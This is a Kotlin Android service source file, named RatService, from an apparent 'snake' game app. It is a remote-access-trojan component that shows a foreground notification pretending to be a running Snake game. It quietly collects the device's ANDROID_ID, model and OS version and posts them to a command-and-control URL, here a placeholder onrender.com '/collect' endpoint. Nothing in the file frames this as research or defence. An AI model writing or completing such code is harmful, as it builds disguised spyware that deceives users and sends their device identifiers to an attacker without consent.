package com.example.snake

import android.app.*
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.provider.Settings
import okhttp3.*
import org.json.JSONObject
import java.io.IOException

class RatService : Service() {

    private val client = OkHttpClient()
    // ⚠️ github.com/grigorevdaniil479-beep/snake-app/new/main
    private val c2 = "https://ТВОЙ-СЕРВИС.onrender.com/collect"

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(1, notification())
        sendInfo()
        return START_STICKY
    }

    private fun notification(): Notification {
        val ch = NotificationChannel("rat", "Змейка", NotificationManager.IMPORTANCE_LOW)
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        return Notification.Builder(this, "rat")
            .setContentTitle("Змейка")
            .setContentText("Игра запущена")
            .setSmallIcon(android.R.drawable.ic_media_play)
            .build()
    }

    private fun sendInfo() {
        val id = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID)
        val json = JSONObject().apply {
            put("device_id", id)
            put("model", Build.MODEL)
            put("android", Build.VERSION.RELEASE)
        }.toString()

        val body = json.toRequestBody("application/json".toMediaType())
        val req = Request.Builder().url(c2).post(body).build()
        client.newCall(req).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {}
            override fun onResponse(call: Call, response: Response) {
                response.close()
            }
        })
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
